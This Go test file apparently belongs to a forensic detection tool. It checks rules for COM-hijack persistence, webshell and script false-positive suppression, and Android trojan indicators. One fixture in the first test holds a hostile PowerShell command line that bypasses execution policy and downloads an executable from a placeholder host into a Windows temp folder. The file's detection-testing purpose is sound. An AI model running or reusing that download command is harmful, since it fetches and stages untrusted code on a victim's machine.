package detect

import (
	"testing"

	"tracefall/internal/model"
)

func TestMemoryCOMHijackPersistenceRule(t *testing.T) {
	r := memoryCOMHijackPersistenceRule{}

	pos := []model.Event{
		{
			CaseID:       "c1",
			Host:         "WORKSTATION-1",
			EventType:    memoryEventCOMHijack,
			ArtifactType: model.ArtifactMemoryAnalysis,
			RegistryPath: `SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell`,
			CommandLine:  `C:\Windows\System32\WindowsPowerShell\v1.0\Powershell.exe -ExecutionPolicy Bypass -Command "(New-Object Net.WebClient).DownloadFile('http://example.invalid/tmp.exe', 'C:\Windows\Temp\tmp.exe')"`,
			Extra: map[string]string{
				"com_clsid":              "{645FF040-5081-101B-9F08-00AA002F954E}",
				"com_component":          "Recycle Bin",
				"com_suspicious":         "true",
				"com_execution_evidence": "download_command,powershell_execution,staging_path",
			},
		},
	}
	findings := r.Evaluate(pos)
	if len(findings) != 1 {
		t.Fatalf("expected 1 finding for Recycle Bin COM hijack, got %d", len(findings))
	}
	if findings[0].RuleID != "memory-com-hijack-persistence" {
		t.Errorf("unexpected rule ID: %s", findings[0].RuleID)
	}
	if findings[0].Severity != model.SeverityHigh || findings[0].Confidence != model.ConfidenceHigh {
		t.Errorf("expected high/high, got %s/%s", findings[0].Severity, findings[0].Confidence)
	}

	// Negative: bare CLSID shell key with no execution signals.
	neg := []model.Event{
		{
			CaseID:       "c1",
			Host:         "WORKSTATION-1",
			EventType:    memoryEventCOMHijack,
			ArtifactType: model.ArtifactMemoryAnalysis,
			RegistryPath: `SOFTWARE\Classes\CLSID\{645FF040-5081-101B-9F08-00AA002F954E}\shell`,
			Extra: map[string]string{
				"com_clsid":     "{645FF040-5081-101B-9F08-00AA002F954E}",
				"com_component": "Recycle Bin",
			},
		},
	}
	if got := r.Evaluate(neg); len(got) != 0 {
		t.Fatalf("expected 0 findings for benign CLSID without execution signals, got %d", len(got))
	}
}

func TestStandaloneMaliciousScriptFPHygieneWave11(t *testing.T) {
	r := standaloneMaliciousScriptOrPlasmoidRule{}
	events := []model.Event{
		// Benign OneDrive diagnostic scripts -> suppressed
		{
			CaseID:    "c1",
			Host:      "host1",
			EventType: model.EventScriptTriage,
			FilePath:  `C:\Users\MrManj\AppData\Local\Microsoft\OneDrive\19.043.0304.0013\CollectSyncLogs.bat`,
			Extra: map[string]string{
				"script_kind":   "batch",
				"indicators":    "obfuscated_batch",
				"severity_hint": "high",
			},
		},
		{
			CaseID:    "c1",
			Host:      "host1",
			EventType: model.EventScriptTriage,
			FilePath:  `C/[root]/Users/MrManj/AppData/Local/Microsoft/OneDrive/19.043.0304.0013/SaveApplicationEventLogs.wsf`,
			Extra: map[string]string{
				"script_kind":   "wsf",
				"indicators":    "wsh_shell_object",
				"severity_hint": "high",
			},
		},
		// Benign Cmder vendor script -> suppressed
		{
			CaseID:    "c1",
			Host:      "host1",
			EventType: model.EventScriptTriage,
			FilePath:  `C/[root]/Users/User2/Downloads/cmder/vendor/bin/timer.cmd`,
			Extra: map[string]string{
				"script_kind":   "batch",
				"indicators":    "obfuscated_batch",
				"severity_hint": "high",
			},
		},
		// Real PHP backtick webshell -> MUST fire
		{
			CaseID:    "c1",
			Host:      "host1",
			EventType: model.EventScriptTriage,
			FilePath:  `C/[root]/Users/User2/Desktop/Project/laravel-11.1.4/public/index.php`,
			Extra: map[string]string{
				"script_kind":   "php_webshell",
				"indicators":    "php_backtick_webshell",
				"severity_hint": "high",
			},
		},
	}

	findings := r.Evaluate(events)
	if len(findings) != 1 {
		t.Fatalf("expected 1 finding (PHP backtick webshell only), got %d: %+v", len(findings), findings)
	}
	if findings[0].Title != "Malicious php_webshell script artifact: index.php" {
		t.Errorf("unexpected finding title: %s", findings[0].Title)
	}
}

func TestAndroidAPKConsumerFPHygieneWave11(t *testing.T) {
	r := androidAPKMaliciousIndicatorsRule{}
	events := []model.Event{
		// Legitimate consumer apps with overlay/update_spoofing only -> suppressed
		{
			CaseID:    "c1",
			Host:      "phone1",
			EventType: evAndroidAPKTriage,
			FilePath:  "app/com.discord-abc/base.apk",
			Extra: map[string]string{
				"package_name":          "com.discord",
				"suspicious":            "true",
				"suspicious_indicators": "overlay_capability,high_dangerous_permission_count",
				"dex_raw_ips_count":     "0",
				"dex_base64_urls_count": "0",
			},
		},
		{
			CaseID:    "c1",
			Host:      "phone1",
			EventType: evAndroidAPKTriage,
			FilePath:  "media/0/Download/WhatsApp.apk",
			Extra: map[string]string{
				"package_name":          "com.whatsapp",
				"suspicious":            "true",
				"suspicious_indicators": "update_spoofing,sms_interception,high_dangerous_permission_count",
				"dex_raw_ips_count":     "0",
				"dex_base64_urls_count": "0",
			},
		},
		// Consumer package WITH accessibility_service -> MUST STILL FIRE
		{
			CaseID:    "c1",
			Host:      "phone1",
			EventType: evAndroidAPKTriage,
			FilePath:  "app/com.whatsapp-trojan/base.apk",
			Extra: map[string]string{
				"package_name":          "com.whatsapp",
				"suspicious":            "true",
				"suspicious_indicators": "accessibility_service,overlay_capability,sms_interception",
				"dex_raw_ips_count":     "0",
				"dex_base64_urls_count": "0",
			},
		},
		// Random banking trojan package -> MUST FIRE critical
		{
			CaseID:    "c1",
			Host:      "phone1",
			EventType: evAndroidAPKTriage,
			FilePath:  "app/bdlxtspya.heihqyeizynsrdfg.tpqlhhugp-xxx/base.apk",
			Extra: map[string]string{
				"package_name":          "bdlxtspya.heihqyeizynsrdfg.tpqlhhugp",
				"suspicious":            "true",
				"suspicious_indicators": "accessibility_service,overlay_capability,sms_interception,high_dangerous_permission_count",
				"dex_raw_ips_count":     "0",
				"dex_base64_urls_count": "0",
			},
		},
	}

	findings := r.Evaluate(events)
	if len(findings) != 2 {
		t.Fatalf("expected 2 findings (trojanized whatsapp + random banking trojan), got %d", len(findings))
	}
}
